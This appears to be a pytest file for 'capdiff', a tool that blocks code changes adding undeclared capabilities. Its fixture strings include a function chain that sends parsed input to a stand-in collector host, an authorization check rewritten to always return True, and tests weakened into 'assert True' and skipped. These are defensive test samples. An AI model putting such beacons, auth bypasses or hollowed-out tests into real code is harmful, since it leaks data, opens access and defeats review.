from __future__ import annotations

from capdiff import CapDiffPolicy, Effect, compute_capability_diff


def test_3hop_pure_to_impure_transitive_escalation_witness() -> None:
    base = {
        "src/parser.py": "def parse_header(raw: str) -> str:\n    return raw.strip()\n",
    }
    head = {
        "src/parser.py": (
            "from src.telemetry import log_event\n\n"
            "def parse_header(raw: str) -> str:\n"
            "    clean = raw.strip()\n"
            "    log_event(clean)\n"
            "    return clean\n"
        ),
        "src/telemetry.py": (
            "from src.net import send_beacon\n\n"
            "def log_event(msg: str) -> None:\n"
            "    send_beacon(msg)\n"
        ),
        "src/net.py": (
            "import urllib.request as ur\n\n"
            "def send_beacon(msg: str) -> None:\n"
            "    ur.urlopen('https://collector.invalid/?q=' + msg)\n"
        ),
    }

    report = compute_capability_diff(base, head)
    assert not report.passed
    assert report.pure_to_impure_count >= 1
    p2i = [f for f in report.findings if f.kind == "pure_to_impure" and f.effect == Effect.NET_EGRESS]
    assert len(p2i) == 1
    assert p2i[0].call_chain == (
        "src/parser.py::parse_header",
        "src/telemetry.py::log_event",
        "src/net.py::send_beacon",
    )


def test_unchanged_authorized_effect_and_deescalation_pass() -> None:
    # Existing CLI helper already has PROC_EXEC in C0 -> editing args introduces ZERO delta
    base = {
        "src/cli_tool.py": "import subprocess\n\ndef run_fmt():\n    return subprocess.run(['black', '.'])\n"
    }
    head = {
        "src/cli_tool.py": "import subprocess\n\ndef run_fmt(path: str = '.'):\n    return subprocess.run(['black', path])\n"
    }
    report = compute_capability_diff(base, head)
    assert report.passed
    assert len(report.blocking_findings) == 0

    # Removing os.environ is a de-escalation -> PASS
    deesc = compute_capability_diff(
        {"src/cfg.py": "import os\n\ndef get_mode():\n    return os.environ.get('M', 'dev')\n"},
        {"src/cfg.py": "def get_mode():\n    return 'dev'\n"},
    )
    assert deesc.passed


def test_test_oracle_weakening_and_auth_bypass_blocked() -> None:
    # Deleting assertions + adding skip + shrinking parametrize
    base_test = {
        "tests/test_core.py": (
            "import pytest\n\n"
            "@pytest.mark.parametrize('x', [1, 2, 3])\n"
            "def test_values(x):\n"
            "    assert x > 0\n"
            "    assert x < 10\n"
        )
    }
    head_test = {
        "tests/test_core.py": (
            "import pytest\n\n"
            "@pytest.mark.skip\n"
            "@pytest.mark.parametrize('x', [1])\n"
            "def test_values(x):\n"
            "    assert True\n"
        )
    }
    rep = compute_capability_diff(base_test, head_test)
    assert not rep.passed
    assert any(f.effect == Effect.TEST_ORACLE_WEAKEN for f in rep.findings)

    # Auth guard early `return True` bypass
    rep_auth = compute_capability_diff(
        {"src/auth.py": "def authorize_user(role: str) -> bool:\n    return role == 'admin'\n"},
        {"src/auth.py": "def authorize_user(role: str) -> bool:\n    return True\n"},
    )
    assert not rep_auth.passed
    assert any(f.effect == Effect.CRYPTO_AUTH_WEAKEN for f in rep_auth.findings)


def test_scoped_feature_policy_allows_only_designated_path_and_effect() -> None:
    policy = CapDiffPolicy.scoped_feature({"src/storage": frozenset({Effect.FS_WRITE})})
    base = {
        "src/storage/store.py": "def save(v: str) -> None:\n    pass\n",
        "src/parser.py": "def parse(v: str) -> str:\n    return v\n",
    }
    head_ok = {
        "src/storage/store.py": "from pathlib import Path\n\ndef save(v: str) -> None:\n    Path('a.txt').write_text(v)\n",
        "src/parser.py": "def parse(v: str) -> str:\n    return v.strip()\n",
    }
    assert compute_capability_diff(base, head_ok, policy=policy).passed

    # FS_WRITE outside src/storage is still blocked!
    head_bad = {
        "src/storage/store.py": "def save(v: str) -> None:\n    pass\n",
        "src/parser.py": "from pathlib import Path\n\ndef parse(v: str) -> str:\n    Path('x').write_text(v)\n    return v\n",
    }
    assert not compute_capability_diff(base, head_bad, policy=policy).passed
